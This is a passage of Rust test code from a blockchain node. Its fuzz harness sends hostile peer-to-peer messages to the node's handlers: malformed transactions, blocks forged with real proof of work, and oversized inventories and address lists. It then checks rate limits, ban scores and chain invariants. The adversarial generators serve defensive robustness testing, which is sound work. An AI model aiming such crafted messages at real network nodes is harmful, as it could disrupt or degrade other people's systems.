        fn edge_u64(&mut self, around: u64) -> u64 {
            match self.below(8) {
                0 => 0,
                1 => 1,
                2 => u64::MAX,
                3 => u64::MAX - 1,
                4 => around.wrapping_sub(1),
                5 => around,
                6 => around.wrapping_add(1),
                _ => self.next_u64(),
            }
        }
        fn edge_u32(&mut self, around: u32) -> u32 {
            match self.below(7) {
                0 => 0,
                1 => u32::MAX,
                2 => u32::MAX - 1,
                3 => around.wrapping_sub(1),
                4 => around,
                5 => around.wrapping_add(1),
                _ => self.next_u64() as u32,
            }
        }
        /// A list size: empty, one, the bound, the bound minus one, or
        /// arbitrary below it.
        fn count(&mut self, max: usize) -> usize {
            match self.below(6) {
                0 => 0,
                1 => 1.min(max),
                2 if self.one_in(4) => max,
                3 if self.one_in(4) => max.saturating_sub(1),
                _ => self.below((max as u64).min(64) + 1) as usize,
            }
        }
    }

    /// Plugs in a fake peer. The other end of its socket is read and discarded
    /// by a thread: the node's replies go out without ever blocking, and the
    /// thread dies with the socket when the peer is disconnected.
    fn plug_in(n: &Node, id: u64, established: bool, outbound: bool) {
        let listener = TcpListener::bind("127.0.0.1:0").expect("listen");
        let stream = TcpStream::connect(listener.local_addr().unwrap()).expect("socket");
        let (mut other, _) = listener.accept().expect("accept");
        std::thread::spawn(move || {
            let mut b = [0u8; 64 * 1024];
            while let Ok(k) = other.read(&mut b) {
                if k == 0 {
                    break;
                }
            }
        });
        let _ = stream.set_write_timeout(Some(Duration::from_secs(5)));
        let addr = stream.peer_addr().unwrap();
        let now = Instant::now();
        n.shared.lock().unwrap().peers.insert(
            id,
            Peer {
                addr,
                writer: Outbox::start(stream).unwrap(),
                rx: Arc::default(),
                outbound,
                snapshot_bucket: TokenBucket::new(now),
                tx_bucket: TokenBucket::for_transactions(now),
                cmpct_bucket: TokenBucket::for_compact_announcements(now),
                user_agent: String::new(),
                channels: false,
                chan_bucket: TokenBucket::for_channel_messages(now),
                reach_bucket: TokenBucket::for_reach_messages(now),
                ping_bucket: TokenBucket::for_pings(now),
                getdata_bucket: TokenBucket::for_getdata(now),
                last_useful: None,
                last_block: None,
                deep_forks: 0,
                headers_bucket: TokenBucket::for_header_requests(now),
                addr_bucket: TokenBucket::for_addresses(now),
                addr_added: 0,
                onion_added: 0,
                expected_headers: 0,
                headers_asked: None,
                headers_renewed: None,
                requested_bodies: HashMap::new(),
                bodies_to_request: VecDeque::new(),
                more_expected: false,
                headers_owed: false,
                version_received: established,
                version_sent: established || outbound,
                handshaked: established,
                ban_score: 0,
                start_height: 0,
                pending: HashMap::new(),
                consecutive_orphans: 0,
                mempool_offered: false,
                version: 0,
                remote_nonce: None,
                last_received: now,
                last_delivered: now,
                body_overdue_rounds: 0,
                last_body_delivered: Instant::now(),
                late_bodies: VecDeque::new(),
                pending_ping: None,
                requested_txs: HashMap::new(),
                announced_waiting: VecDeque::new(),
                connected_at: now,
            },
        );
    }

    /// Each peer pays for its own reach messages: one that spends its budget
    /// is cut off, and another peer still has all of its own (red-team
    /// findings R1 and R2). A peer below protocol 6 has none at all.
    #[test]
    fn each_peer_has_its_own_reach_budget() {
        let n = Node::new(NETWORK, Chain::new(NETWORK, genesis_block(NETWORK)));
        for id in 1..=3u64 {
            plug_in(&n, id, true, false);
        }
        let mut g = n.shared.lock().unwrap();
        for id in 1..=2u64 {
            g.peers.get_mut(&id).unwrap().version = crate::wire::NAME_ACTIVATION_VERSION;
        }
        g.peers.get_mut(&3).unwrap().version = crate::wire::NAME_ACTIVATION_VERSION - 1;
        for _ in 0..PEER_REACH_BUCKET_MAX {
            assert!(reach_budget(&mut g, 1));
        }
        assert!(!reach_budget(&mut g, 1), "the burst is spent");
        for _ in 0..PEER_REACH_BUCKET_MAX {
            assert!(reach_budget(&mut g, 2), "another peer keeps its own");
        }
        assert!(!reach_budget(&mut g, 3), "an older peer sends none");
        assert!(!reach_budget(&mut g, 99), "nor an unknown one");
    }

    /// Mines a header as is: the work is real, the content is whatever the
    /// caller chose. This is what gets a hostile message past the header
    /// checks and down to the deep paths.
    struct Miner {
        table: Option<Arc<crate::memhard::PowTable>>,
    }

    impl Miner {
        fn mine(&mut self, mut h: BlockHeader) -> Option<BlockHeader> {
            let epoch = crate::memhard::epoch_of(h.height);
            if self.table.as_ref().map(|t| t.epoch()) != Some(epoch) {
                self.table = Some(Arc::new(crate::memhard::PowTable::build(
                    crate::memhard::TableParams::for_network(NETWORK),
                    epoch,
                )));
            }
            let t = self.table.as_ref().unwrap();
            crate::pow::mine_with_table(&mut h, t, 5_000_000).ok()?;
            Some(h)
        }
    }

    /// What the fuzzer knows about the node's chain, to aim right.
    struct Known {
        active: Vec<Hash256>,
        coinbases: Vec<Hash256>,
        pending: Vec<Hash256>,
        /// Last genuinely valid block built and not yet delivered.
        next_valid: Option<Block>,
    }

    fn header_on(tip: &BlockHeader, tip_id: Hash256, a: &mut Prng) -> BlockHeader {
        BlockHeader {
            version: 1,
            prev_block: tip_id,
            merkle_root: a.hash(),
            uncles_root: Hash256::ZERO,
            miner: a.hash(),
            time: tip.time.wrapping_add(1),
            bits: crate::consensus::INITIAL_BITS,
            height: tip.height.wrapping_add(1),
            nonce: a.next_u64(),
        }
    }

    /// A hostile transaction: many inputs, huge witnesses, bad signatures,
    /// amounts on the edges, real or invented inputs.
    fn hostile_tx(a: &mut Prng, known: &Known) -> Transaction {
        let n_in = match a.below(5) {
            0 => 0,
            1 => 1,
            2 => a.below(600) as usize,
            _ => 1 + a.below(4) as usize,
        };
        let big_witness = a.one_in(20);
        let inputs = (0..n_in)
            .map(|_| {
                let prev_out = match a.below(4) {
                    0 if !known.coinbases.is_empty() => OutPoint {
                        txid: known.coinbases[a.below(known.coinbases.len() as u64) as usize],
                        index: a.edge_u32(0),
                    },
                    1 => OutPoint::COINBASE,
                    _ => OutPoint {
                        txid: a.hash(),
                        index: a.edge_u32(0),
                    },
                };
                let size = if big_witness {
                    a.below(64 * 1024) as usize
                } else {
                    a.below(96) as usize
                };
                TxIn {
                    prev_out,
                    witness: Witness {
                        pubkey: a.bytes(size / 2),
                        signature: a.bytes(size),
                    },
                    sequence: a.edge_u32(0),
                }
            })
            .collect();
        let n_out = match a.below(4) {
            0 => 0,
            1 => a.below(300) as usize,
            _ => 1 + a.below(3) as usize,
        };
        let outputs = (0..n_out)
            .map(|_| TxOut {
                value: Amount::from_units(a.edge_u64(crate::consensus::MIN_OUTPUT_VALUE)),
                scheme: if a.one_in(2) {
                    SchemeId::LamportOts
                } else {
                    SchemeId::MlDsa65
                },
                pubkey_hash: a.hash(),
            })
            .collect();
        Transaction {
            version: a.edge_u32(1),
            inputs,
            outputs,
            lock_time: a.edge_u64(0),
        }
    }

    fn targeted_hash(a: &mut Prng, known: &Known) -> Hash256 {
        match a.below(4) {
            0 if !known.active.is_empty() => {
                known.active[a.below(known.active.len() as u64) as usize]
            }
            1 if !known.pending.is_empty() => {
                known.pending[a.below(known.pending.len() as u64) as usize]
            }
            2 => Hash256::ZERO,
            _ => a.hash(),
        }
    }

    fn inv_kind(a: &mut Prng) -> InvKind {
        match a.below(3) {
            0 => InvKind::Tx,
            1 => InvKind::Block,
            _ => InvKind::CompactBlock,
        }
    }

    /// A message of variant `v`, with fields chosen to hit the edges. Also
    /// returns `true` if the message carries a genuinely valid block that
    /// extends the tip.
    fn message(
        v: u64,
        a: &mut Prng,
        n: &Node,
        known: &mut Known,
        miner: &mut Miner,
    ) -> (Message, bool) {
        let (tip, tip_id, height, local_nonce) = {
            let g = n.shared.lock().unwrap();
            (g.chain.tip(), g.chain.tip_id(), g.chain.height(), g.nonce)
        };
        let m = match v {
            0 => Message::Version {
                version: match a.below(4) {
                    0 => MIN_PROTOCOL_VERSION - 1,
                    1 => PROTOCOL_VERSION,
                    2 => u32::MAX,
                    _ => a.next_u64() as u32,
                },
                timestamp: a.edge_u64(unix_now()),
                nonce: if a.one_in(8) {
                    local_nonce
                } else {
                    a.edge_u64(local_nonce)
                },
                user_agent: String::from_utf8_lossy(&a.bytes_up_to(65)).into_owned(),
                start_height: a.edge_u64(height),
            },
            1 => Message::VerAck,
            2 => Message::Ping(a.next_u64()),
            3 => Message::Pong(a.next_u64()),
            4 => Message::GetHeaders {
                locator: (0..a.count(crate::wire::MAX_LOCATOR))
                    .map(|_| targeted_hash(a, known))
                    .collect(),
                stop: targeted_hash(a, known),
            },
            5 => {
                // A sequence of headers chained onto the tip or elsewhere, with
                // right or wrong height, difficulty and time.
                let k = a.count(crate::wire::MAX_HEADERS);
                let mut prev = tip;
                let mut prev_id = if a.one_in(6) { a.hash() } else { tip_id };
                let mut v = Vec::with_capacity(k);
                for _ in 0..k {
                    let mut h = header_on(&prev, prev_id, a);
                    match a.below(10) {
                        0 => h.height = a.edge_u64(prev.height),
                        1 => h.bits = a.edge_u32(crate::consensus::INITIAL_BITS),
                        2 => h.time = a.edge_u64(prev.time),
                        3 => h.prev_block = a.hash(),
                        _ => {}
                    }
                    prev = h;
                    prev_id = h.block_id();
                    v.push(h);
                }
                Message::Headers(v)
            }
            6 | 7 => {
                let k = if a.one_in(40) {
                    crate::wire::MAX_INV
                } else {
                    a.count(crate::wire::MAX_INV)
                };
                let items: Vec<InvItem> = (0..k)
                    .map(|_| InvItem {
                        kind: inv_kind(a),
                        hash: targeted_hash(a, known),
                    })
                    .collect();
                if v == 6 {
                    Message::Inv(items)
                } else {
                    Message::GetData(items)
                }
            }
            8 => {
                // A block: genuinely valid, mutated, or forged with real work
                // but a wrong body.
                match a.below(4) {
                    0 => {
                        // A block set aside is only worth anything if it still
                        // extends the tip.
                        let kept = known
                            .next_valid
                            .take()
                            .filter(|b| b.header.prev_block == tip_id);
                        let b = kept.unwrap_or_else(|| {
                            n.with_chain(|c| {
                                c.mine_block(
                                    a.hash(),
                                    SchemeId::LamportOts,
                                    &[],
                                    c.tip().time + 1,
                                    5_000_000,
                                )
                            })
                            .expect("regtest mining")
                        });
                        return (Message::Block(Box::new(b)), true);
                    }
                    1 => {
                        let mut b = n
                            .with_chain(|c| {
                                c.mine_block(
                                    a.hash(),
                                    SchemeId::LamportOts,
                                    &[],
                                    c.tip().time + 1,
                                    5_000_000,
                                )
                            })
                            .expect("regtest mining");
                        known.next_valid = Some(b.clone());
                        match a.below(5) {
                            0 => b.header.height = a.edge_u64(b.header.height),
                            1 => b.header.time = a.edge_u64(b.header.time),
                            2 => b.transactions.clear(),
                            3 => b.transactions.push(hostile_tx(a, known)),
                            _ => b.transactions[0].outputs[0].value = Amount::from_units(u64::MAX),
                        }
                        Message::Block(Box::new(b))
                    }
                    2 => {
                        // Real work, body inconsistent with the rules.
                        let mut b = n.with_chain(|c| {
                            c.mining_candidate(
                                a.hash(),
                                SchemeId::LamportOts,
                                &[],
                                c.tip().time + 1,
                            )
                        });
                        b.transactions.push(hostile_tx(a, known));
                        b.header.merkle_root = b.compute_merkle_root();
                        if let Some(h) = miner.mine(b.header) {
                            b.header = h;
                        }
                        Message::Block(Box::new(b))
                    }
                    _ => Message::Block(Box::new(Block {
                        header: header_on(&tip, tip_id, a),
                        transactions: (0..a.below(3)).map(|_| hostile_tx(a, known)).collect(),
                        uncles: Vec::new(),
                    })),
                }
            }
            9 => Message::Tx(Box::new(hostile_tx(a, known))),
            10 => {
                // Compact block: header with or without real work, random
                // short identifiers, absurd counts, missing coinbase.
                let header = match a.below(4) {
                    0 | 1 => miner
                        .mine(header_on(&tip, tip_id, a))
                        .unwrap_or_else(|| header_on(&tip, tip_id, a)),
                    2 => n.with_chain(|c| c.tip()),
                    _ => header_on(&tip, tip_id, a),
                };
                if a.one_in(6) {
                    // Consistent announcement: the root covers the coinbase
                    // and an invalid transaction, the work is real. The
                    // reconstruction succeeds, validation must refuse.
                    let mut b = n.with_chain(|c| {
                        c.mining_candidate(a.hash(), SchemeId::LamportOts, &[], c.tip().time + 1)
                    });
                    let t = hostile_tx(a, known);
                    b.transactions.push(t);
                    b.header.merkle_root = b.compute_merkle_root();
                    if let Some(h) = miner.mine(b.header) {
                        b.header = h;
                    }
                    let mut c = CompactBlock::from_block(&b, a.next_u64());
                    if a.one_in(2) {
                        // We hold back the transaction: it will have to be
                        // requested again.
                        known.pending.push(b.header.block_id());
                    } else {
                        c.prefilled.push((1, b.transactions[1].clone()));
                        c.short_ids.clear();
                    }
                    return (Message::CmpctBlock(Box::new(c)), false);
                }
                let n_ids = match a.below(5) {
                    0 => crate::compact::MAX_TX_PER_BLOCK,
                    1 => crate::compact::MAX_TX_PER_BLOCK - 1,
                    _ => a.below(40) as usize,
                };
                let mut prefilled = Vec::new();
                match a.below(4) {
                    0 => {}
                    1 => prefilled.push((a.edge_u32(0), hostile_tx(a, known))),
                    _ => {
                        prefilled.push((0, hostile_tx(a, known)));
                        for _ in 0..a.below(4) {
                            prefilled.push((a.edge_u32(n_ids as u32), hostile_tx(a, known)));
                        }
                    }
                }
                let c = CompactBlock {
                    header,
                    nonce: a.next_u64(),
                    short_ids: (0..n_ids)
                        .map(|_| a.next_u64() & 0x0000_ffff_ffff_ffff)
                        .collect(),
                    prefilled,
                    uncles: (0..a.count(64))
                        .map(|_| header_on(&tip, tip_id, a))
                        .collect(),
                };
                known.pending.push(c.header.block_id());
                if known.pending.len() > 64 {
                    known.pending.remove(0);
                }
                Message::CmpctBlock(Box::new(c))
            }
            11 => Message::GetBlockTxn {
                block: targeted_hash(a, known),
                indices: (0..if a.one_in(30) {
                    crate::wire::MAX_BLOCK_TXN
                } else {
                    a.count(crate::wire::MAX_BLOCK_TXN)
                })
                    .map(|_| a.edge_u32(0))
                    .collect(),
            },
            12 => Message::BlockTxn {
                block: targeted_hash(a, known),
                txs: (0..a.below(4)).map(|_| hostile_tx(a, known)).collect(),
            },
            13 => Message::GetAddr,
            14 => {
                let k = if a.one_in(4) {
                    crate::wire::MAX_ADDR
                } else {
                    a.count(crate::wire::MAX_ADDR)
                };
                Message::Addr(
                    (0..k)
                        .map(|_| NetAddr {
                            ip: match a.below(6) {
                                0 => [127, 0, 0, 1],
                                1 => [10, a.next_u64() as u8, 0, 1],
                                2 => [192, 168, 1, a.next_u64() as u8],
                                3 => [255, 255, 255, 255],
                                _ => {
                                    let b = a.next_u64().to_le_bytes();
                                    [b[0], b[1], b[2], b[3]]
                                }
                            },
                            port: if a.one_in(8) { 0 } else { a.next_u64() as u16 },
                            last_seen: a.edge_u64(unix_now()),
                        })
                        .collect(),
                )
            }
            15 => Message::Reject {
                command: String::from_utf8_lossy(&a.bytes_up_to(65)).into_owned(),
                reason: String::from_utf8_lossy(&a.bytes_up_to(257)).into_owned(),
            },
            16 => Message::GetSnapshot,
            17 => Message::SnapshotInfo {
                height: a.edge_u64(height),
                tip: a.hash(),
                commitment: a.hash(),
                size: a.edge_u64(0),
                chunks: a.edge_u32(0),
            },
            18 => Message::GetSnapshotChunk {
                index: a.edge_u32(0),
            },
            _ => Message::SnapshotChunk {
                index: a.edge_u32(0),
                data: a.bytes_up_to(4096),
            },
        };
        (m, false)
    }

    const VARIANTS: u64 = 20;

    /// The module's bounds, checked after every step.
    fn check_invariants(n: &Node, context: &str, check_book: bool) {
        assert!(!n.shared.is_poisoned(), "{context}: lock poisoned");
        let g = n.shared.lock().unwrap();
        for (id, p) in &g.peers {
            assert!(
                p.pending.len() <= MAX_PENDING_RECONSTRUCTIONS,
                "{context}: peer {id}, {} pending reconstructions",
                p.pending.len()
            );
            assert!(
                p.requested_bodies.len() <= MAX_BODIES_IN_FLIGHT,
                "{context}: peer {id}, {} bodies in flight",
                p.requested_bodies.len()
            );
            assert!(
                p.bodies_to_request.len() <= MAX_PENDING_BODIES,
                "{context}: peer {id}, {} bodies queued",
                p.bodies_to_request.len()
            );
            assert!(
                p.expected_headers <= MAX_EXPECTED_HEADERS,
                "{context}: peer {id}, {} expected header replies",
                p.expected_headers
            );
            assert!(
                p.snapshot_bucket.tokens <= SNAPSHOT_BUCKET_MAX,
                "{context}: snapshot bucket"
            );
            assert!(
                p.tx_bucket.tokens <= TX_BUCKET_MAX,
                "{context}: transaction bucket"
            );
            assert!(
                p.cmpct_bucket.tokens <= CMPCT_BUCKET_MAX,
                "{context}: compact bucket"
            );
            assert!(
                p.headers_bucket.tokens <= HEADERS_BUCKET_MAX,
                "{context}: header bucket"
            );
            assert!(
                p.addr_bucket.tokens <= ADDR_BUCKET_MAX,
                "{context}: address bucket"
            );
            assert!(
                !p.handshaked || p.version_received,
                "{context}: peer {id} established without `Version`"
            );
        }
        assert!(
            g.mempool.bytes() <= crate::mempool::MEMPOOL_MAX_BYTES,
            "{context}: mempool beyond its cap"
        );
        assert!(
            g.book.groups() <= crate::addr::MAX_GROUPS,
            "{context}: {} groups in the address book",
            g.book.groups()
        );
        if check_book {
            let all = g.book.all();
            assert!(
                all.len() <= crate::addr::MAX_GROUPS * crate::addr::MAX_PER_GROUP,
                "{context}: {} addresses in the address book",
                all.len()
            );
            let limit = unix_now() + crate::addr::FUTURE_TOLERANCE;
            for e in all {
                assert!(e.addr.port != 0, "{context}: zero port in the address book");
                assert!(
                    crate::addr::routable(e.addr.ip, true),
                    "{context}: non-routable address in the address book"
                );
                assert!(
                    e.addr.last_seen <= limit,
                    "{context}: address seen in the future"
                );
            }
        }
    }

    /// Necessary conditions for an adopted block, checked without going
    /// through the chain: parent, recomputed work, shape, coinbase within the
    /// subsidy.
    fn independently_valid(b: &Block, parent: Hash256, context: &str) {
        use crate::pow::PowEngine;
        assert_eq!(
            b.header.prev_block, parent,
            "{context}: wrong parent adopted"
        );
        assert!(
            crate::pow::Q21Pow::new(NETWORK).check(&b.header).is_ok(),
            "{context}: block without work adopted"
        );
        assert!(
            b.check_shape().is_ok(),
            "{context}: malformed block adopted"
        );
        assert_eq!(
            b.transactions.len(),
            1,
            "{context}: invented transaction adopted"
        );
        let paid = b.transactions[0].total_output().expect("sum").units();
        assert!(
            paid <= crate::emission::block_subsidy(b.header.height).units(),
            "{context}: coinbase beyond the subsidy"
        );
    }

    /// What a seed observed, for the report.
    #[derive(Default)]
    struct Tally {
        messages: BTreeMap<&'static str, (u64, Duration)>,
        valid_blocks: u64,
        drops: u64,
        /// Generated messages larger than a frame, hence discarded.
        oversized: u64,
    }

    /// Prints the seed and the step if a step panics, whatever it is.
    struct FailureReporter {
        seed: u64,
        step: u64,
        command: &'static str,
    }

    impl Drop for FailureReporter {
        fn drop(&mut self) {
            if std::thread::panicking() {
                eprintln!(
                    "FUZZ FAILURE: seed {:#x}, step {}, message `{}`. \
                     Replay with Q21_FUZZ_SEED={:#x} Q21_FUZZ_SEEDS=1",
                    self.seed, self.step, self.command, self.seed
                );
            }
        }
    }

    fn env_u64(name: &str) -> Option<u64> {
        let v = std::env::var(name).ok()?;
        let v = v.trim();
        match v.strip_prefix("0x") {
            Some(h) => u64::from_str_radix(h, 16).ok(),
            None => v.parse().ok(),
        }
    }

    /// One seed: `iterations` messages spread over several peers, then the
    /// proof that the node still synchronizes an honest peer.
    fn campaign(seed: u64, iterations: u64, tally: &mut Tally) {
        let n = Node::new(NETWORK, Chain::new(NETWORK, genesis_block(NETWORK)));
        let mut a = Prng(seed);
        let mut miner = Miner { table: None };
        let mut known = Known {
            active: vec![n.tip_id()],
            coinbases: Vec::new(),
            pending: Vec::new(),
            next_valid: None,
        };
        // Four established peers, two that are not, in each direction.
        let mut ids: Vec<u64> = Vec::new();
        let mut next_id = 1u64;
        for i in 0..6u64 {
            plug_in(&n, next_id, i < 4, i % 2 == 0);
            ids.push(next_id);
            next_id += 1;
        }
        let mut reporter = FailureReporter {
            seed,
            step: 0,
            command: "",
        };

        for step in 0..iterations {
            reporter.step = step;
            let slot = a.below(ids.len() as u64) as usize;
            let id = ids[slot];
            // Handshake messages and the most common ones come back more
            // often: they open the paths of the others.
            let v = if a.one_in(5) {
                a.below(2)
            } else {
                a.below(VARIANTS)
            };
            reporter.command = "(generation)";
            let (m, valid) = message(v, &mut a, &n, &mut known, &mut miner);
            // What the decoder would refuse never reaches `handle`.
            if m.frame(n.magic).len() > HEADER_LEN + MAX_PAYLOAD {
                tally.oversized += 1;
                continue;
            }
            let cmd = m.command();
            reporter.command = cmd;
            let (before, established) = {
                let g = n.shared.lock().unwrap();
                (
                    g.chain.tip_id(),
                    g.peers.get(&id).map(|p| p.handshaked).unwrap_or(false),
                )
            };
            let block = match &m {
                Message::Block(b) => Some(b.header),
                _ => None,
            };

            let start = Instant::now();
            let keep = n.handle(id, m);
            let elapsed = start.elapsed();

            let e = tally.messages.entry(cmd).or_default();
            e.0 += 1;
            e.1 = e.1.max(elapsed);
            let context = format!("seed {seed:#x}, step {step}, `{cmd}`");
            assert!(
                elapsed < HANDLE_THRESHOLD,
                "{context}: handle took {elapsed:?}"
            );
            check_invariants(&n, &context, step % 64 == 0);
            if keep {
                // A kept peer is below the threshold: otherwise a penalty was
                // counted without anyone disconnecting.
                let score = n.shared.lock().unwrap().peers.get(&id).map(|p| p.ban_score);
                assert!(
                    score.unwrap_or(0) < BAN_THRESHOLD,
                    "{context}: peer {id} kept with a score of {score:?}"
                );
            }

            // The chain only advances on a genuinely valid block, and such a
            // block coming from an established peer is always adopted.
            let after = n.tip_id();
            if valid && established {
                let h = block.expect("valid block");
                assert_eq!(after, h.block_id(), "{context}: valid block rejected");
                tally.valid_blocks += 1;
                known.active.push(after);
                let cb = n.with_chain(|c| c.block_by_id(&after).map(|b| b.transactions[0].txid()));
                known.coinbases.extend(cb);
            } else if valid {
                assert_eq!(after, before, "{context}: block adopted from a stranger");
            } else if after != before {
                // A mutation can leave a block valid: in regtest the target is
                // easy. The tip is then only allowed to move if the adopted
                // block passes checks redone here, outside the chain's code
                // path.
                assert!(established, "{context}: block adopted from a stranger");
                let b = n
                    .with_chain(|c| c.block_by_id(&after))
                    .expect("body of the tip");
                independently_valid(&b, before, &context);
                tally.valid_blocks += 1;
                known.active.push(after);
                known.coinbases.push(b.transactions[0].txid());
            }

            // A disconnected peer is replaced by a newcomer, established or
            // not: that is what an attacker who reconnects would do.
            if !keep {
                tally.drops += 1;
                n.disconnect(id);
                plug_in(&n, next_id, a.one_in(2), a.one_in(2));
                ids[slot] = next_id;
                next_id += 1;
            }

            // From time to time, maintenance runs as if a minute had passed:
            // body deadlines, re-requests, disconnections.
            if step % 256 == 255 {
                reporter.command = "(maintenance)";
                if let Some(past) =
                    Instant::now().checked_sub(BODY_TIMEOUT + Duration::from_secs(1))
                {
                    let mut g = n.shared.lock().unwrap();
                    for p in g.peers.values_mut() {
                        for t in p.requested_bodies.values_mut() {
                            *t = past;
                        }
                    }
                }
                n.maintain_peers();
                check_invariants(
                    &n,
                    &format!("seed {seed:#x}, step {step}, maintenance"),
                    false,
                );
                for id in ids.iter_mut() {
                    if !n.shared.lock().unwrap().peers.contains_key(id) {
                        tally.drops += 1;
                        plug_in(&n, next_id, a.one_in(2), a.one_in(2));
                        *id = next_id;
                        next_id += 1;
                    }
                }
            }
        }

        // --- Honest progress after the storm: a handshake completed the
        // normal way, then a valid block adopted.
        reporter.command = "honest sync";
        plug_in(&n, next_id, false, false);
        let honest = next_id;
        let height = n.height();
        assert!(n.handle(
            honest,
            Message::Version {
                version: PROTOCOL_VERSION,
                timestamp: unix_now(),
                nonce: 0x5eed_0000_0000_0001,
                user_agent: "honest".into(),
                start_height: height + 1,
            }
        ));
        assert!(n.handle(honest, Message::VerAck));
        let b = n
            .with_chain(|c| {
                c.mine_block(
                    Hash256([7u8; 32]),
                    SchemeId::LamportOts,
                    &[],
                    c.tip().time + 1,
                    5_000_000,
                )
            })
            .expect("regtest mining");
        let bid = b.header.block_id();
        assert!(n.handle(honest, Message::Block(Box::new(b))));
        assert_eq!(
            n.tip_id(),
            bid,
            "seed {seed:#x}: the node no longer synchronizes an honest peer"
        );
        assert_eq!(n.height(), height + 1);
        check_invariants(&n, "end", true);
        drop(reporter);
        n.shutdown();
    }

    #[test]
    fn handler_fuzz() {
        let iterations = env_u64("Q21_FUZZ_ITERATIONS").unwrap_or(6_000);
        let seeds = env_u64("Q21_FUZZ_SEEDS").unwrap_or(3);
        let first = env_u64("Q21_FUZZ_SEED").unwrap_or(0x51_2100);
        let start = Instant::now();
        let mut tally = Tally::default();
        for k in 0..seeds {
            campaign(first.wrapping_add(k), iterations, &mut tally);
        }
        let total: u64 = tally.messages.values().map(|(c, _)| *c).sum();
        eprintln!(
            "handler fuzz: {seeds} seed(s) from {first:#x}, \
             {total} messages, {} valid blocks adopted, {} disconnections, \
             {} discarded as larger than a frame, in {:?}",
            tally.valid_blocks,
            tally.drops,
            tally.oversized,
            start.elapsed()
        );
        for (cmd, (c, max)) in &tally.messages {
            eprintln!("  {cmd:<12} {c:>9} messages, handle max {max:?}");
        }
    }

    /// Well-formed bytes of a `seals` answer of zero to two entries, sometimes
    /// random instead. Entries are of one rising output so their order holds.
    fn page_bytes(a: &mut Prng) -> Vec<u8> {
        if a.one_in(4) {
            return a.bytes_up_to(600);
        }
        let n = a.below(3) as u16;
        let mut b = vec![0u8]; // after: none
        b.push(if n > 0 { a.below(2) as u8 } else { 0 }); // more
        b.extend_from_slice(&n.to_le_bytes());
        let mut index = 0u32;
        for _ in 0..n {
            index = index.wrapping_add(1 + a.below(5) as u32);
            b.extend_from_slice(&[0u8; 32]); // funding txid, fixed so index orders
            b.extend_from_slice(&index.to_le_bytes());
            for _ in 0..4 {
                b.extend_from_slice(a.hash().as_bytes()); // keys (2) + starts (2)
            }
            b.extend_from_slice(&(1u16 + a.next_u64() as u16).to_le_bytes()); // delay != 0
            b.extend_from_slice(&1u32.to_le_bytes()); // side 0 latest k = 1: "some"
            b.extend_from_slice(a.hash().as_bytes());
            b.extend_from_slice(&0u32.to_le_bytes()); // side 1: none
            b.extend_from_slice(&[0u8; 32]);
        }
        b
    }

    /// A `seal`, `getseals` or `seals` message: well formed, edge, or random.
    fn seal_message(a: &mut Prng) -> Option<Message> {
        use crate::seals::page::{Page, Question};
        use crate::seals::{Seal, CONDITION_LEN};
        match a.below(3) {
            0 => {
                let bytes = if a.one_in(4) {
                    a.bytes_up_to(400)
                } else {
                    let mut b = Vec::new();
                    b.extend_from_slice(a.hash().as_bytes());
                    b.extend_from_slice(&(a.next_u64() as u32).to_le_bytes());
                    b.push(a.below(4) as u8); // side: 0/1 valid, 2/3 refused
                    let k = match a.below(4) {
                        0 => 0u32,
                        1 => a.next_u64() as u32,
                        _ => 1 + a.below(256) as u32,
                    };
                    b.extend_from_slice(&k.to_le_bytes());
                    b.extend_from_slice(a.hash().as_bytes());
                    if a.one_in(2) {
                        b.extend_from_slice(&(CONDITION_LEN as u16).to_le_bytes());
                        b.extend(a.bytes(CONDITION_LEN));
                    }
                    b
                };
                Seal::decode(&bytes).ok().map(Message::Seal)
            }
            1 => {
                let _ = Question::decode(&a.bytes_up_to(60));
                // Built straight, so edge values the decoder refuses (most of 0
                // or past the cap) still reach the handler.
                let after = a.one_in(2).then(|| crate::tx::OutPoint {
                    txid: a.hash(),
                    index: a.next_u64() as u32,
                });
                Some(Message::GetSeals(Question {
                    after,
                    most: a.next_u64() as u16,
                }))
            }
            _ => Page::decode(&page_bytes(a)).ok().map(Message::Seals),
        }
    }

    /// The handlers of the seal messages of version 8 — `seal`, `getseals`,
    /// `seals` — fed in every order and in both roles, well formed, on the
    /// edges, and random. A panic on a network thread stops the whole process
    /// (it serves no request: see
    /// `shutdown::stop_when_a_thread_dies`), so none is tolerated; nor a lock
    /// held abnormally long, and the node still follows the chain when it is over.
    #[test]
    fn seal_handlers_survive_every_order_and_role() {
        let seeds = env_u64("Q21_FUZZ_SEEDS").unwrap_or(2);
        let iterations = env_u64("Q21_FUZZ_ITERATIONS").unwrap_or(4_000);
        let mut fed = 0u64;
        for s in 0..seeds {
            let mut a = Prng(0x5EA1_0000_0000u64.wrapping_add(s));
            let n = Node::new(NETWORK, Chain::new(NETWORK, genesis_block(NETWORK)));
            let ready = |n: &Node| {
                for (id, outbound) in [(1u64, true), (2u64, false)] {
                    if !n.shared.lock().unwrap().peers.contains_key(&id) {
                        plug_in(n, id, true, outbound);
                    }
                    let mut g = n.shared.lock().unwrap();
                    let p = g.peers.get_mut(&id).unwrap();
                    p.version = crate::wire::PROTOCOL_VERSION;
                    p.channels = true;
                    p.ban_score = 0; // kept both roles across the run
                }
            };
            for step in 0..iterations {
                ready(&n);
                let id = if a.one_in(2) { 1 } else { 2 };
                let Some(m) = seal_message(&mut a) else {
                    continue;
                };
                fed += 1;
                let cmd = m.command();
                let start = Instant::now();
                let _ = n.handle(id, m);
                let took = start.elapsed();
                assert!(
                    took < HANDLE_THRESHOLD,
                    "seed {s:#x}, step {step}, `{cmd}`: handle took {took:?}"
                );
            }
            // Still alive: it takes the block of an honest peer.
            assert_eq!(n.height(), 0);
            plug_in(&n, 3, true, false);
            let miner = Node::new(NETWORK, Chain::new(NETWORK, genesis_block(NETWORK)));
            crate::net::tests_util::mine_locally(&miner, 1);
            let block = miner.with_chain(|c| c.block_at(1).unwrap());
            assert!(n.handle(3, Message::Block(Box::new(block))));
            assert_eq!(n.height(), 1);
        }
        eprintln!("seal handler fuzz: {seeds} seed(s), {fed} seal messages handled");
    }
}

/// Targeted tests that came out of the review of the handlers.
#[cfg(test)]
mod tests_handler_review {
    use super::*;
    use crate::chain::genesis_block;
    use crate::wire::NetAddr;

    const NETWORK: Network = Network::Regtest;

    fn node() -> Node {
        Node::new(NETWORK, Chain::new(NETWORK, genesis_block(NETWORK)))
    }

    fn anonymous_peer(n: &Node, id: u64) -> TcpListener {
        let listener = TcpListener::bind("127.0.0.1:0").expect("listen");
        let stream = TcpStream::connect(listener.local_addr().unwrap()).expect("socket");
        let addr = stream.peer_addr().unwrap();
        let now = Instant::now();
        n.shared.lock().unwrap().peers.insert(
            id,
            Peer {
